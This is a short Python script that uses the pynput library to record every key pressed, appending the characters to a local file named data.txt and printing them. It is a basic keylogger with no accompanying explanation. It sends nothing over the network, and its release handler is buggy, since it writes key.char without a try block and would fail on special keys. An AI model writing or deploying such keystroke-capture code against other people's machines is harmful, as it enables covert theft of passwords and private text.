from pynput import keyboard 

  
with open("data.txt","a") as file:
  
  def on_press(key):
      try:
           print(f"the is {key.char}")
           file.write(key.char)
      except AttributeError:
          print('special key {0} pressed'.format(
              key))
  
  def on_release(key):
      file.write(key.char)
      if key == keyboard.Key.esc:
          # Stop listener
          return False
          
  
  # Collect events until released
  with keyboard.Listener(
          on_press=on_press,
          on_release=on_release) as listener:
      listener.join()